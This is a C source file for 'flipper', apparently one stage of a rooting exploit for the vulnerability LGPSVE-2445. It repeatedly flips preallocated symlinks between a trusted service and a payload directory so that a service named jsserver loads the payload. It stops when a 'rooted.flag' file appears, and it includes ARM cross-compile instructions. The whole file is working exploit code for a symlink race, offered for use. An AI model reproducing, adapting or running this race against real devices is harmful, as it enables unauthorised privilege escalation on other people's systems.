/*
 * flipper - the LGPSVE-2445 symlink flipper.
 *
 * stage.sh has already preallocated the symlinks base/link0 .. base/link{max-1},
 * all pointing at the trusted service. We flip the current one between the
 * trusted service and the payload directory in a tight loop, advance to the
 * next one when the race page makes jsserver write base/controlN, and stop
 * when base/rooted.flag (the payload won) or base/stop.flag (the launcher
 * gave up) appears.
 *
 * Usage: flipper <base> <max> <trusted>
 *
 * Build: arm-linux-gnueabi-gcc -march=armv7-a -mthumb -Os -static -s -o flipper flipper.c
 */

#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

/* write how the flipper's run ended into helper.log, so someone debugging the
 * race by hand never has to guess what an empty log means */
static void log_end(const char *logpath, const char *why, long idx, unsigned long n)
{
    char buf[128];
    int len = snprintf(buf, sizeof buf, "%s after %lu flips at link %ld\n", why, n, idx);
    if (len >= (int)sizeof buf)
        len = sizeof buf - 1;
    int fd = open(logpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        write(fd, buf, len);
        close(fd);
    }
}

int main(int argc, char **argv)
{
    if (argc != 4)
        return 2;

    char *base = argv[1];
    long max = atol(argv[2]);
    char *trusted = argv[3];

    char payload[PATH_MAX], link[PATH_MAX], tmp[PATH_MAX], ctl[PATH_MAX];
    char rooted[PATH_MAX], stop[PATH_MAX], log[PATH_MAX];

    snprintf(payload, sizeof payload, "%s/payload", base);
    snprintf(log,    sizeof log,    "%s/helper.log", base);
    snprintf(rooted, sizeof rooted, "%s/rooted.flag", base);
    snprintf(stop,   sizeof stop,   "%s/stop.flag", base);

    long idx = 0;
    unsigned long n = 0;
    const char *target = trusted;

    snprintf(link, sizeof link, "%s/link%ld", base, idx);
    snprintf(tmp,  sizeof tmp,  "%s/link%ld_t", base, idx);
    snprintf(ctl,  sizeof ctl,  "%s/control%ld", base, idx + 1);

    for (;;) {
        /* checking the flags on every flip would slow the race down, every 1024th is enough */
        if (n % 1024 == 0 && (access(rooted, F_OK) == 0 || access(stop, F_OK) == 0))
            break;

        /* the race page made jsserver write controlN, so linkN is the path being
         * raced now - catch up with the page in one go, in case we got starved
         * and it raced ahead while we were flipping an older link */
        while (idx + 1 < max && access(ctl, F_OK) == 0) {
            idx++;
            snprintf(link, sizeof link, "%s/link%ld", base, idx);
            snprintf(tmp,  sizeof tmp,  "%s/link%ld_t", base, idx);
            snprintf(ctl,  sizeof ctl,  "%s/control%ld", base, idx + 1);
        }

        /* symlink + rename is atomic: jsserver sees either the old or the new target,
         * never a missing link */
        if (symlink(target, tmp) || rename(tmp, link)) {
            log_end(log, strerror(errno), idx, n);
            return 1;
        }

        target = (target == trusted) ? payload : trusted;
        n++;
    }

    log_end(log, access(rooted, F_OK) == 0 ? "rooted.flag" : "stop.flag", idx, n);
    return 0;
}
